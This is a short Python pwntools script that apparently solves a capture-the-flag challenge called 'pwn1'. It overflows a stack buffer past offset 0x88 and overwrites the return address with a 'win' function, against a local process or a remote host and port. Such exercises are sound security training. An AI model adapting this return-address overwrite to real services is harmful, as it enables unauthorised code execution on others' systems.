from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn1"
exe = ELF(_path)
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

_win = 0x40130C

def main():
    payload = flat({0x88 : p(0xdeadbeef) + p(_win)})
    print(payload)
    chall.sendlineafter(b'name:', payload)
    check()

if __name__ == "__main__":
    main()
